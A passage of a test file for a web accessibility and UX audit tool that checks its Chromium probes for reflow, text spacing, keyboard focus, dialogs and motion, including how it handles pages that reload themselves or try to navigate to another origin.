      if (forceReload) input.launch = (opts) => launchUxChromium({ ...opts, ignoreDefaultArgs: [] });
      const out = await runDynamicPass(input);
      expect(out.dialogs).toEqual([]);
      expectCacheMeasurement(out.bfcache);
      if (forceReload) {
        expect(out.bfcache.restored).toBe(false);
        expect(requests).toBe(7);
      }
      expect(out.reflow).toBeNull();
      expect(out.textSpacing).toBeNull();
      const message = 'the page answered Chromium with HTTP 503, so it was not probed';
      expect(out.errors).toEqual([{ probe: 'text-spacing', message }, { probe: 'reflow', message }]);
      expect(out.keyboard).toEqual({ stops: 1, obscured: [], noIndicator: [] });
      expect(out.motion).toEqual({ animations: [] });
      expect(documents).toBe(6);
    });
  }, 120_000);

  it.each([0, 200])('measures nothing when the page tries to leave %i ms after load', async (delay) => {
    const hits = [];
    let documents = 0;
    await otherOrigin(hits, (other) => withServer((req, res) => {
      if (req.url === '/') documents = nextProbeLoad(req, res, documents);
      res.writeHead(200, { 'content-type': 'text/html' });
      // The first visits, for the layout, keyboard and motion probes, begin with the fourth load.
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><title>t</title><p>audited</p>'
        + (documents > 3 ? `<script>addEventListener('load', () => setTimeout(() => { location.href = '${other}/late'; }, ${delay}));</script>` : ''));
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(hits).toEqual([]);
      expect(JSON.stringify(out)).not.toContain('INTERNAL-TOKEN');
      // If the redirect interrupts the shared load, both layout probes report
      // the refusal. Otherwise text spacing reports it and reflow sees Chromium's error page.
      const errorPage = 'the page left the audited origin (it is on chrome-error://chromewebdata/), so it was not probed';
      expect(out.errors).toEqual([
        { probe: 'text-spacing', message: refusedFor(other) },
        { probe: 'reflow', message: expect.toBeOneOf([refusedFor(other), errorPage]) },
        { probe: 'keyboard', message: refusedFor(other) },
        { probe: 'motion', message: refusedFor(other) },
      ]);
      expect(PROBES.filter((probe) => out[probe] === null)).toEqual(['reflow', 'textSpacing', 'keyboard', 'motion']);
    }));
  }, 120_000);

  it('drops only the reflow facts when the page loads itself again and its server answers with an error', async () => {
    let documents = 0;
    await withServer((req, res) => {
      if (req.url === '/') documents = nextProbeLoad(req, res, documents);
      // The fourth load is the one for the layout probes. The page asks for the next one itself, once it is 320 px wide.
      const down = documents === 5;
      res.writeHead(down ? 503 : 200, { 'content-type': 'text/html' });
      res.end(down ? '<!doctype html><title>Down</title><p>Try again later.</p>' : '<!doctype html><meta name="viewport" content="width=device-width"><title>t</title><p>audited</p>'
        + '<script>matchMedia("(max-width: 320px)").addEventListener("change", () => location.reload());</script>');
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(out.errors).toEqual([{ probe: 'reflow', message: 'the page navigated while the reflow probe ran, so its result was dropped' }]);
      expect(PROBES.filter((probe) => out[probe] === null)).toEqual(['reflow']);
      expect(documents).toBe(7);
    });
  }, 120_000);

  it('keeps every other fact when only the load for the motion probe fails', async () => {
    let documents = 0;
    await withServer((req, res) => {
      if (req.url !== '/') {
        res.writeHead(404);
        res.end();
        return;
      }
      documents = nextProbeLoad(req, res, documents);
      // It is the last one.
      res.writeHead(documents === 6 ? 503 : 200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><p>audited</p><button id="ok" type="button">OK</button>');
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(out.errors).toEqual([{ probe: 'motion', message: 'the page answered Chromium with HTTP 503, so it was not probed' }]);
      expect(PROBES.filter((probe) => out[probe] === null)).toEqual(['motion']);
      expect(documents).toBe(6);
    });
  }, 120_000);

  it('runs the later probes after a load that ended on an error page of Chromium', async () => {
    let documents = 0;
    await withServer((req, res) => {
      if (req.url !== '/') {
        res.writeHead(404);
        res.end();
        return;
      }
      documents = nextProbeLoad(req, res, documents);
      // The second load is the one for the dialogs. An error without a body makes Chromium show a page of its own.
      const failed = documents === 2;
      res.writeHead(failed ? 502 : 200, { 'content-type': 'text/html' });
      res.end(failed ? '' : '<!doctype html><meta name="viewport" content="width=device-width"><title>t</title><p>audited</p>');
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(out.errors).toEqual([{ probe: 'dialogs', message: expect.stringContaining('net::ERR_HTTP_RESPONSE_CODE_FAILURE') }]);
      expect(out.dialogs).toBeNull();
      expectCacheMeasurement(out.bfcache);
      expect(out.textSpacing).toEqual({ clipped: [] });
      expect(out.reflow).toMatchObject({ clientWidth: 320, scrollWidth: 320 });
      expect(out.keyboard).toEqual({ stops: 0, obscured: [], noIndicator: [] });
      expect(out.motion).toEqual({ animations: [] });
      expect(documents).toBe(6);
    });
  }, 120_000);

  it('measures with the content that scripts add after the load event, and the text spacing before it resizes the page', async () => {
    await withServer((req, res) => {
      const late = req.url === '/content';
      // Later than a page with nothing on it would have been measured.
      setTimeout(() => {
        res.writeHead(200, { 'content-type': 'text/html' });
        res.end(late ? '<div id="box" style="width: 600px"><p id="cut" style="font: 16px/20px monospace; height: 20px; width: 96px; overflow: hidden">Total due</p></div>'
          + '<div style="height: 2000px"></div><p id="offer">Offer</p>'
          : '<!doctype html><meta name="viewport" content="width=device-width"><title>t</title>'
            + '<style>#offer { transform: translateY(40px); transition: transform .6s } #offer.seen { transform: none }</style><main></main>'
            + '<script>const io = new IntersectionObserver((all) => all.forEach((e) => e.target.classList.toggle("seen", e.isIntersecting)));'
            + 'fetch("/content").then((r) => r.text()).then((html) => { document.querySelector("main").innerHTML = html; io.observe(document.getElementById("offer")); });'
            + 'addEventListener("resize", () => { document.getElementById("cut").style.height = "auto"; });</script>');
      }, late ? 400 : 0);
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(out.errors).toEqual([]);
      expect(out.reflow.offenders.map((o) => o.selector)).toEqual(['#box']);
      expect(out.textSpacing.clipped.map((b) => b.selector)).toEqual(['#cut']);
      expect(out.motion.animations.map((a) => a.selector)).toEqual(['#offer']);
    });
  }, 120_000);

  /** What the pass finds on a page with a box that slides in and is wider than 320 px, and a link behind a cookie bar. */
  const shopWith = (script) => withServer((req, res) => {
    res.writeHead(200, { 'content-type': 'text/html' });
    res.end('<!doctype html><meta name="viewport" content="width=device-width"><title>t</title><style>body { margin: 0 }'
      + '@keyframes slide { from { transform: translateX(-90px) } } #intro { width: 400px; animation: slide 2s } #terms { position: absolute; top: 790px }'
      + '#cookies { position: fixed; left: 0; right: 0; bottom: 0; height: 80px; background: #fff }</style>'
      + '<h1 id="intro">Welcome</h1><a id="terms" href="#x">Terms</a><div id="cookies">We use cookies. <button id="accept" type="button">Accept</button></div>'
      + `<script>${script}</script>`);
  }, async (base) => {
    const out = await runDynamicPass(httpInput(base, { maxKeyboardTabs: 5 }));
    expect(out.errors).toEqual([]);
    expect(out.reflow.offenders).toMatchObject([{ selector: '#intro' }]);
    expect(out.keyboard.obscured).toMatchObject([{ selector: '#terms', coveredBy: '#cookies' }]);
    expect(out.motion.animations).toMatchObject([{ selector: '#intro' }]);
    return out;
  });

  it('gives the layout, keyboard and motion probes a first visit, whatever was tapped and stored before', async () => {
    const out = await shopWith(`
      const bar = document.getElementById('cookies');
      document.getElementById('accept').addEventListener('click', () => {
        localStorage.consent = sessionStorage.consent = 1;
        document.cookie = 'consent=1; max-age=999';
        bar.remove();
      });
      if (localStorage.consent || sessionStorage.consent || document.cookie.includes('consent')) bar.remove();
      if (sessionStorage.seen) document.getElementById('intro').remove();
      sessionStorage.seen = 1;`);
    expect(out.interactions.attempted).toContainEqual({ kind: 'tap', target: '#accept' });
  }, 120_000);

  it('measures a page that loads itself again, on a first visit or when its width changes', async () => {
    await shopWith(`
      if (!localStorage.version) addEventListener('load', () => { localStorage.version = 2; location.reload(); });
      matchMedia('(max-width: 400px)').addEventListener('change', () => setTimeout(() => location.reload(), 100));`);
  }, 120_000);

  it('drops a dialog result read after the page left for another origin', async () => {
    const hits = [];
    await otherOrigin(hits, (other) => withServer((req, res) => {
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><p>audited</p>'
        + '<button id="open" type="button" aria-haspopup="dialog">Open</button><dialog id="d" aria-label="Notice"><p>Leaving</p></dialog>'
        + '<script>const d = document.getElementById("d"); document.getElementById("open").addEventListener("click", () => d.showModal());'
        + `d.addEventListener('close', () => { location.href = '${other}/after-close'; });</script>`);
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base, { maxTaps: 0 }));
      expect(hits).toEqual([]);
      // Focus went back to the trigger before the page left; nothing read on Chromium's error page may say otherwise.
      expect((out.dialogs ?? []).filter((d) => d.closed && !d.restoredToTrigger)).toEqual([]);
      expect(out.errors.map((e) => e.message)).toContain(refusedFor(other));
    }));
  }, 120_000);

  it('reports an HTTP error answered to Chromium only as a probe error, with no finding about the error page', async () => {
    // The static fetch gets the page; Chromium gets a 503 (a bot check or a flaky origin).
    await withServer((req, res) => {
      const chromium = /Chrome\//.test(req.headers['user-agent'] ?? '');
      res.writeHead(chromium ? 503 : 200, { 'content-type': 'text/html' });
      res.end('<!doctype html><html lang="en"><meta name="viewport" content="width=device-width"><title>t</title><p>page</p><button>Retry</button>');
    }, async (base) => {
      const res = await auditRuntimeUx({ url: `${base}/`, dynamic: true, write: false, brand: null, timestamp: FIXED_TS });
      expect(res.raw.errors).toEqual([{ phase: 'dynamic', message: 'navigate: the page answered Chromium with HTTP 503, so it was not probed' }]);
      expect(res.metrics.bfcache).toBeNull();
      expect(res.metrics.inp).toBeNull();
      expect(res.violations.all.map((v) => v.id)).not.toContain('atelier/runtime-ux/bfcache-not-restored');
    });
  }, 120_000);

  it('keeps the main frame on the audited origin when a tap or a later load tries to leave', async () => {
    const hits = [];
    let documents = 0;
    await otherOrigin(hits, (other) => withServer((req, res) => {
      if (req.url !== '/') {
        res.writeHead(404);
        res.end();
        return;
      }
      documents += 1;
      // The first load is the audited page; every later load answers with a redirect to the other origin.
      if (documents > 1) {
        res.writeHead(302, { location: `${other}/later` });
        res.end();
        return;
      }
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><p id="audited">audited</p><button id="go" type="button">Go</button>'
        + `<script>document.getElementById('go').addEventListener('click', () => { location.href = '${other}/by-tap'; });</script>`);
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(hits).toEqual([]);
      expect(out.navigation).toMatchObject({ status: 200, finalUrl: '/' });
      expect(out.rendered.html).toContain('id="audited"');
      expect(out.sweep.interactive.map((t) => t.selector)).toEqual(['#go']);
      expect(out.interactions.attempted.map((a) => a.target)).toContain('#go');
      // The reloads of the later probes were redirected, so those probes did not run.
      expect(out.dialogs).toBeNull();
      expect(out.bfcache).toBeNull();
      expect(out.reflow).toBeNull();
      expect(out.textSpacing).toBeNull();
      expect(out.keyboard).toBeNull();
      expect(out.motion).toBeNull();
      expect(out.errors.map((e) => e.probe)).toEqual(['interactions', 'dialogs', 'bfcache', 'text-spacing', 'reflow', 'keyboard', 'motion', 'navigate']);
      expect(out.errors[0].message).toMatch(/^navigated-away: tapping #go left the page/);
      expect(new Set(out.errors.slice(3).map((e) => e.message))).toEqual(new Set([refusedFor(other)]));
      expect(JSON.stringify(out)).not.toContain('INTERNAL-TOKEN');
    }));
  }, 120_000);

  it('drops only the keyboard facts when the page reloads itself or leaves as a control gets focus', async () => {
    const hits = [];
    const dropped = 'the page navigated while the keyboard probe ran, so its result was dropped';
    await otherOrigin(hits, async (other) => {
      for (const [go, message] of [
        ['location.reload()', dropped], ["location.href = '/elsewhere'", dropped], [`location.href = '${other}/on-focus'`, refusedFor(other)],
      ]) {
        await withServer((req, res) => {
          res.writeHead(200, { 'content-type': 'text/html' });
          res.end(req.url === '/elsewhere' ? '<!doctype html><title>t</title><a href="#x">Link</a>' : '<!doctype html><meta name="viewport" content="width=device-width"><title>t</title>'
            + '<button id="open" type="button" aria-haspopup="dialog">Open</button><dialog id="d" aria-label="Notice"><p>Notice</p></dialog>'
            + '<script>document.getElementById("open").addEventListener("click", () => document.getElementById("d").showModal());</script>'
            + `<a href="/other" onfocus="${go}">Other</a>${'<p><a href="#x">Link</a></p>'.repeat(20)}`);
        }, async (base) => {
          // No Tab in the interaction probe, so that nothing but the walk gets to the link.
          const out = await runDynamicPass(httpInput(base, { maxTabs: 0, maxTaps: 0, maxKeyboardTabs: 40 }));
          expect(out.keyboard, go).toBeNull();
          expect(out.errors, go).toEqual([{ probe: 'keyboard', message }]);
          expect(out.dialogs, go).toMatchObject([{ trigger: '#open', opened: true, closed: true, restoredToTrigger: true }]);
          expectCacheMeasurement(out.bfcache);
          expect(out.motion, go).toEqual({ animations: [] });
        });
      }
    });
    expect(hits).toEqual([]);
  }, 120_000);

  it('holds a refused navigation only against the probe that it stopped', async () => {
    const hits = [];
    await otherOrigin(hits, (other) => withServer((req, res) => {
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><title>t</title>'
        + '<p id="cut" style="font: 16px/20px monospace; height: 20px; width: 96px; overflow: hidden">Total due</p>'
        + '<button id="pay" type="button">Pay</button><div style="width: 400px; height: 2000px"></div>'
        + `<script>const leave = () => { location.href = '${other}/checkout'; };`
        // The tap, the layout that gets 320 px wide, and the scrolling of the motion probe.
        + 'document.getElementById("pay").addEventListener("click", leave); addEventListener("scroll", leave);'
        + 'matchMedia("(max-width: 320px)").addEventListener("change", () => setTimeout(leave, 150));</script>');
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(hits).toEqual([]);
      expect(out.textSpacing.clipped.map((b) => b.selector)).toEqual(['#cut']);
      expect(out.keyboard).toEqual({ stops: 1, obscured: [], noIndicator: [] });
      // Not what Chromium's error page looks like.
      expect([out.reflow, out.motion]).toEqual([null, null]);
      expect(out.errors).toEqual([
        { probe: 'interactions', message: expect.stringMatching(/^navigated-away: tapping #pay left the page/) },
        ...['reflow', 'motion', 'navigate'].map((probe) => ({ probe, message: refusedFor(other) })),
      ]);
    }));
  }, 120_000);

  it('loads the page anew for each probe when a redirect has given its URL a fragment', async () => {
    let loads = 0;
    await withServer((req, res) => {
      if (req.url === '/app') loads = nextProbeLoad(req, res, loads, 4); // static fetch before Chromium
      if (req.url === '/') res.writeHead(302, { location: '/app#/home' });
      else res.writeHead(req.url === '/app' ? 200 : 404, { 'content-type': 'text/html' });
      res.end(req.url === '/app' ? '<!doctype html><html lang="en"><meta name="viewport" content="width=device-width"><title>t</title><p>Shop</p>' : '');
    }, async (base) => {
      const res = await auditRuntimeUx({
        url: `${base}/`, dynamic: true, write: false, brand: null, timestamp: FIXED_TS, dynamicLimits: { settleMs: 100, maxTabs: 1, maxKeyboardTabs: 1 },
      });
      expect(res.raw.errors).toEqual([]);
      // Once for the static pass. In Chromium for the sweep, the dialogs, the bfcache, the layout, the keyboard and motion.
      expect(loads).toBe(7);
    });
  }, 120_000);

  it('follows a same-origin redirect and leaves frames of other origins alone', async () => {
    const hits = [];
    await otherOrigin(hits, (other) => withServer((req, res) => {
      if (req.url === '/') {
        res.writeHead(302, { location: '/home' });
        res.end();
        return;
      }
      res.writeHead(req.url === '/home' ? 200 : 404, { 'content-type': 'text/html' });
      res.end(`<!doctype html><meta name="viewport" content="width=device-width"><p>home</p><iframe src="${other}/frame"></iframe>`);
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(out.errors).toEqual([]);
      expect(out.navigation).toMatchObject({ status: 200, finalUrl: '/home' });
      expect(hits).toContain('GET /frame');
      expectCacheMeasurement(out.bfcache);
    }));
  }, 120_000);

  it('records a missing local document as a failed navigation', async () => {
    const { dir, cleanup } = tempDir('ux-dyn-gone-');
    try {
      writeFiles(dir, { 'index.html': '<p>x</p>' });
      const root = safeRealpath(dir);
      const filePath = join(root, 'index.html');
      rmSync(filePath);
      const out = await runDynamicPass({ page: { kind: 'file', url: pathToFileURL(filePath).href, filePath, root }, limits: { settleMs: 100, maxTabs: 1 } });
      expect(out.errors).toEqual([{ probe: 'navigate', message: expect.stringContaining('HTTP 404') }]);
      expect(out.navigation).toBeNull();
      expect(out.rendered).toBeNull();
      expect(out.sweep).toBeNull();
    } finally {
      cleanup();
    }
  }, 120_000);
});

describe.skipIf(!chromiumAvailable)('layout, keyboard and motion probes in Chromium', () => {
  const REFLOW = 'reflow-horizontal-scroll-at-320';
  const SPACING = 'text-spacing-clips-content';
  const VIEWPORT = '<meta name="viewport" content="width=device-width, initial-scale=1">';
  // Monospace fonts are 0.55 to 0.6 em a character everywhere, so the widths below hold whatever font a machine has.
  const MONO = 'font: 16px/20px "Courier New", monospace';
  let doc = { html: '', css: '', headers: {} };
  let server;
  let browser;
  let page;

  beforeAll(async () => {
    server = http.createServer((req, res) => {
      const css = req.url === '/site.css';
      res.writeHead(css || req.url === '/' ? 200 : 404, css ? { 'content-type': 'text/css' } : { 'content-type': 'text/html; charset=utf-8', ...doc.headers });
      res.end(css ? doc.css : doc.html);
    });
    await new Promise((r) => server.listen(0, '127.0.0.1', r));
    browser = await launchUxChromium(LAUNCH_OPTIONS);
    page = await browser.newPage({ ...pluginRequire('playwright').devices['Pixel 7'] });
    for (const f of ['observers.js', 'sweep.js', 'layout.js', 'keyboard.js']) await page.addInitScript({ path: join(DYNAMIC_DIR, 'browser', f) });
  }, 120_000);

  afterAll(async () => {
    await browser?.close();
    server.closeAllConnections();
    await new Promise((r) => server.close(r));
  });

  const address = () => `http://127.0.0.1:${server.address().port}/`;
  function serve(body, css = '', { head = VIEWPORT, html = '<html lang="en">', headers = {} } = {}) {
    doc = { css, headers, html: `<!doctype html>${html}<head><title>t</title>${head}<link rel="stylesheet" href="/site.css"></head><body>${body}</body></html>` };
  }
  /** Serve a page and load it as the dynamic pass does. */
  async function open(...args) {
    serve(...args);
    await freshLoad(page, address());
  }
  const reflowOf = async (...args) => {
    await open(...args);
    return probeReflow(page);
  };
  const spacingOf = async (...args) => {
    await open(...args);
    return probeTextSpacing(page);
  };
  /** What a rule makes of the page served last, with the given facts. */
  const judge = async (id, facts) => runRule(
    RULES.find((r) => r.id === `atelier/runtime-ux/${id}`),
    await contextFor({ 'index.html': doc.html, 'site.css': doc.css }, { dynamic: { ...emptyFacts(), ...facts } }),
  );
  const selectors = (list) => list.map((x) => x.selector);
  /** What a whole audit says about one rule. */
  const outcome = (res, id) => {
    const full = `atelier/runtime-ux/${id}`;
    const { status, suppressed } = res.raw.rules.find((r) => r.id === full);
    return { status, suppressed, nodes: selectors(res.raw.violations.find((v) => v.ruleId === full)?.nodes ?? []) };
  };

  const TABLE = `<table><tr>${'<td>Column</td>'.repeat(12)}</tr></table>`;
  const IMAGE = '<img src="data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==" width="600" height="40" alt="Map">';

  it('names a box with a fixed width once, by its own selector', async () => {
    const facts = await reflowOf(
      '<div id="box"><p>Fixed width.</p><div class="inner">As wide as the box.</div></div><p>Text</p>',
      'body { margin: 0 } #box, .inner { width: 600px }',
    );
    expect(facts).toEqual({
      viewport: { width: 320, height: 256 }, clientWidth: 320, scrollWidth: 600, vertical: false, clipped: false,
      offenders: [{ selector: '#box', tag: 'div', widthPx: 600, pastPx: 280, text: false, exempt: false }],
    });
    const r = await judge(REFLOW, { reflow: facts });
    expect(r).toMatchObject({ status: 'failed', incomplete: [] });
    expect(selectors(r.nodes)).toEqual(['#box']);
    // A minimum width on the page itself is one finding too, not one for each block in it.
    expect(selectors((await reflowOf('<h1>Title</h1><p>Text</p>', 'body { min-width: 600px }')).offenders)).toEqual(['body']);
    // Every box is listed: some of them can be ignored in the markup, which only the report knows.
    expect((await reflowOf('<p class="wide">Text</p>'.repeat(8), '.wide { width: 600px }')).offenders).toHaveLength(8);
  }, 60_000);

  it('waits for a script that lays the page out again a while after the resize', async () => {
    const facts = await reflowOf(
      '<div id="box">Sized by a script</div><script>const fit = () => { document.getElementById("box").style.width = `${document.documentElement.clientWidth}px`; };'
      + 'fit(); addEventListener("resize", () => setTimeout(fit, 200));</script>',
      'body { margin: 0 }',
    );
    expect(facts).toMatchObject({ clientWidth: 320, scrollWidth: 320, offenders: [] });
  }, 60_000);

  it('measures a page that loads itself again when its width changes', async () => {
    for (const script of [
      'matchMedia("(max-width: 400px)").addEventListener("change", () => location.reload());',
      'const width = () => document.documentElement.clientWidth, own = width(); addEventListener("resize", () => setTimeout(() => { if (width() !== own) location.reload(); }, 100));',
    ]) {
      // The first run puts the width back, so the page is on its way again when the second one loads it.
      for (const run of [1, 2]) {
        const { offenders } = await reflowOf(`<div id="box">Text</div><script>${script}</script>`, 'body { margin: 0 } #box { width: 400px }');
        expect(selectors(offenders), `${script} run ${run}`).toEqual(['#box']);
      }
    }
  }, 60_000);

  it('passes a wide table in a box that scrolls and asks for review of bare two-dimensional content', async () => {
    const css = 'body { margin: 0 } .scroll { overflow-x: auto } .row { display: flex } .grid { display: grid }';
    const fits = await reflowOf(`<div class="scroll">${TABLE}</div><div class="scroll">${IMAGE}</div>`, css);
    expect(fits).toMatchObject({ clientWidth: 320, scrollWidth: 320, offenders: [] });
    expect((await judge(REFLOW, { reflow: fits })).status).toBe('passed');

    for (const [body, selector] of [
      [TABLE, 'body > table'],
      [IMAGE, 'body > img'],
      ['<iframe width="600" height="40" title="Map" srcdoc="<p>Map</p>"></iframe>', 'body > iframe'],
      // Boxes that are only as wide as what they hold.
      [`<a href="/map">${IMAGE}</a>`, 'body > a'],
      [`<div class="row"><figure>${IMAGE}</figure></div>`, 'body > div.row > figure'],
    ]) {
      const facts = await reflowOf(body, css);
      expect(facts.offenders.map((o) => [o.selector, o.exempt]), selector).toEqual([[selector, true]]);
      expect(await judge(REFLOW, { reflow: facts }), selector).toMatchObject({ status: 'incomplete', nodes: [] });
    }

    // Here the table makes the paragraph next to it as wide, and that has to be scrolled to read.
    const stretched = await reflowOf(`<div class="grid"><section><p>${'Plain text. '.repeat(40)}</p>${TABLE}</section></div>`, css);
    expect(stretched.offenders.map((o) => [o.selector, o.exempt])).toEqual([['body > div.grid > section', false]]);
  }, 60_000);

  it('does not excuse a bar for an icon that fits the screen, nor a form for the picture above it', async () => {
    const icon = '<svg width="24" height="24"><rect width="24" height="24"/></svg>';
    const css = 'body { margin: 0 } .bar, .form { width: 600px } .bar { display: flex; justify-content: space-between } .form input { width: 100% }';
    for (const [body, selector] of [
      [`<header class="bar"><a href="#home">Shop</a><a href="#menu" aria-label="Menu">${icon}</a></header>`, 'body > header.bar'],
      [`<main class="form">${IMAGE}<p><label>Name <input></label></p></main>`, 'body > main.form'],
    ]) {
      const facts = await reflowOf(body, css);
      expect(facts.offenders.map((o) => [o.selector, o.exempt]), selector).toEqual([[selector, false]]);
      expect((await judge(REFLOW, { reflow: facts })).status, selector).toBe('failed');
    }
  }, 60_000);

  it('asks for review when html or body hides the overflow, or when nothing visible explains it', async () => {
    const box = '<div id="box">Fixed width.</div>';
    for (const css of ['body { overflow-x: hidden }', 'html { overflow-x: clip }', 'html, body { overflow-x: hidden }']) {
      const facts = await reflowOf(box, `${css} body { margin: 0 } #box { width: 600px }`);
      expect(facts, css).toMatchObject({ clientWidth: 320, scrollWidth: 600, clipped: true, offenders: [{ selector: '#box', exempt: false }] });
      expect(await judge(REFLOW, { reflow: facts }), css).toMatchObject({ status: 'incomplete', nodes: [] });
    }
    const unseen = await reflowOf(box, 'body { margin: 0 } #box { width: 600px; visibility: hidden }');
    expect(unseen).toMatchObject({ scrollWidth: 600, clipped: false, offenders: [] });
    expect(selectors((await judge(REFLOW, { reflow: unseen })).incomplete)).toEqual(['document']);

    // Both at once: the page does not scroll, and hides nothing that could be seen.
    const drawer = await reflowOf(box, 'body { margin: 0; overflow-x: hidden } #box { width: 600px; visibility: hidden }');
    expect(drawer).toMatchObject({ scrollWidth: 600, clipped: true, offenders: [] });
    expect(await judge(REFLOW, { reflow: drawer })).toMatchObject({ status: 'passed', incomplete: [] });
  }, 60_000);

  it('leaves a page without a viewport meta to viewport-meta-missing', async () => {
    const facts = await reflowOf('<div id="box">Fixed width.</div>', '#box { width: 1200px }', { head: '' });
    expect(facts.clientWidth).toBe(980);
    expect(await judge(REFLOW, { reflow: facts })).toMatchObject({ status: 'notApplicable', reason: expect.stringContaining('980 px wide') });
    expect((await judge('viewport-meta-missing', { reflow: facts })).status).toBe('failed');
  }, 60_000);

  it('judges a page that its own viewport meta lays out wider than the screen', async () => {
    const facts = await reflowOf('<div id="box">Fixed width.</div>', 'body { margin: 0 } #box { width: 600px }', {
      head: '<meta name="viewport" content="width=device-width, initial-scale=0.9">',
    });
    expect(facts.scrollWidth).toBe(600);
    expect(facts.clientWidth).toBeGreaterThan(340);
    expect((await judge('viewport-meta-missing', { reflow: facts })).status).toBe('passed');
    expect(selectors((await judge(REFLOW, { reflow: facts })).nodes)).toEqual(['#box']);
  }, 60_000);

  it('names the element whose text runs out of a box that itself ends in time', async () => {
    const facts = await reflowOf(
      `<h1>${'Donaudampfschiff'.repeat(4)}</h1><pre>${'x'.repeat(60)}</pre><p><b class="boxless">${'z'.repeat(58)}</b></p><p class="cut">${'y'.repeat(90)}</p>`,
      `body { margin: 0; ${MONO} } h1, pre { margin: 0; font: inherit } .boxless { display: contents } .cut { overflow: hidden }`,
    );
    expect(facts.offenders.map((o) => [o.selector, o.text, o.exempt])).toEqual([
      ['body > h1', true, false], ['body > pre', true, false], ['body > p:nth-of-type(1)', true, false],
    ]);
    for (const { pastPx, selector } of facts.offenders) expect(pastPx, selector).toBeGreaterThan(200);
  }, 60_000);

  it('skips what is fixed to the screen, cut off by its container or in a slider built with a shadow root', async () => {
    const facts = await reflowOf(
      '<div class="bar">Fixed to the screen</div>'
      + '<div class="moved"><div class="bar" id="moved">Fixed inside a transform</div></div>'
      + '<div class="frame"><div class="badge">Cut off by its container</div></div>'
      + '<div class="plain"><div class="badge" id="out">The box around it is not its container</div></div>'
      + '<x-slider><div class="slide">One</div><div class="slide">Two</div></x-slider>'
      + '<script>const s = document.querySelector("x-slider").attachShadow({ mode: "open" });'
      + 's.innerHTML = "<div style=\'display: flex; overflow: hidden\'><slot></slot></div>";</script>',
      'body { margin: 0 } .bar { position: fixed; left: 0; width: 900px } .moved { transform: translateX(0); height: 40px } .moved .bar { width: 700px }'
      + '.frame, .plain { overflow: hidden; height: 40px } .frame { position: relative } .badge { position: absolute; left: 250px; width: 200px }'
      + '.slide { flex: 0 0 800px }',
    );
    expect(facts.scrollWidth).toBe(700);
    expect(facts.offenders.map((o) => [o.selector, o.pastPx])).toEqual([['#moved', 380], ['#out', 130]]);
  }, 60_000);

  it('skips what CSS containment holds in and what lies above the top of the page', async () => {
    const wide = '<p class="wide">Wider than the box around it</p>';
    const facts = await reflowOf(
      `<div class="layout">${wide}</div><div class="paint">${wide}</div><div class="lazy">${wide}</div><div class="above">${wide}</div><div id="box">Too wide</div>`,
      'body { margin: 0 } .wide { width: 900px } .layout { contain: layout } .paint { contain: paint } .lazy { content-visibility: auto }'
      + '.above { position: absolute; top: -200px; height: 100px } #box { width: 340px }',
    );
    expect(facts.scrollWidth).toBe(340);
    expect(facts.offenders.map((o) => [o.selector, o.pastPx])).toEqual([['#box', 20]]);
  }, 60_000);

  it('measures towards the left in a right-to-left page and does not judge vertical text', async () => {
    const rtl = await reflowOf('<div id="box">Fixed width.</div>', 'body { margin: 0 } #box { width: 600px }', { html: '<html lang="ar" dir="rtl">' });
    expect(rtl).toMatchObject({ scrollWidth: 600, offenders: [{ selector: '#box', pastPx: 280 }] });
    const vertical = await reflowOf(`<p>${'Text '.repeat(400)}</p>`, 'html { writing-mode: vertical-rl }');
    expect(vertical).toMatchObject({ clientWidth: 320, vertical: true, offenders: [] });
    expect(vertical.scrollWidth).toBeGreaterThan(400);
    expect((await judge(REFLOW, { reflow: vertical })).status).toBe('notApplicable');
  }, 60_000);

  // "Total due" is 86 px wide and fits; with the text spacing it is 106 px and wraps.
  const LABEL = `body { margin: 0; ${MONO} } .label { margin: 0 0 8px; width: 96px; height: 20px; overflow: hidden }`;

  it('flags a label that is cut off only once the text spacing applies, and none of its near misses', async () => {
    const facts = await spacingOf(
      '<p class="label" id="cut">Total due</p><p class="label eased" id="eased">Total due</p>'
      + '<p class="label grows">Total due</p><p class="label scrolls">Total due</p><p class="label">Total due on the first of May</p>'
      + '<p>Total <span class="unseen">amount in euros</span> due</p>'
      + '<p class="label dots" id="dots">Total due</p><p class="label clamp" id="clamp">Total due</p>',
      `${LABEL} .eased { transition: all 5s } .grows { height: auto; min-height: 20px } .scrolls { overflow: auto }
      .unseen { position: absolute; width: 1px; height: 1px; overflow: hidden; clip-path: inset(50%); white-space: nowrap }
      .dots { white-space: nowrap; text-overflow: ellipsis }
      .clamp { height: auto; display: -webkit-box; -webkit-box-orient: vertical; -webkit-line-clamp: 1 }`,
    );
    const box = (selector, shortened) => ({ selector, tag: 'p', text: 'Total due', cutPx: expect.any(Number), shortened, cutBefore: false });
    expect(facts.clipped).toEqual([box('#cut', false), box('#eased', false), box('#dots', true), box('#clamp', true)]);
    for (const { selector, cutPx } of facts.clipped) expect(cutPx, selector).toBeGreaterThan(2);
    const r = await judge(SPACING, { textSpacing: facts });
    expect(selectors(r.nodes)).toEqual(['#cut', '#eased']);
    expect(selectors(r.incomplete)).toEqual(['#dots', '#clamp']);
  }, 60_000);

  it('applies each of the four values', async () => {
    // Each box has room for its text with three of them.
    const facts = await spacingOf(
      `<div id="lines">Line one<br>Line two</div><div id="letters">Donaudampfschiff</div><div id="words">${'a '.repeat(15).trim()}</div><div id="paragraphs"><p>One</p><p>Two</p></div>`,
      `body { margin: 0; ${MONO} } div { overflow: hidden } div + div { line-height: 24px } p { margin: 0 0 8px }
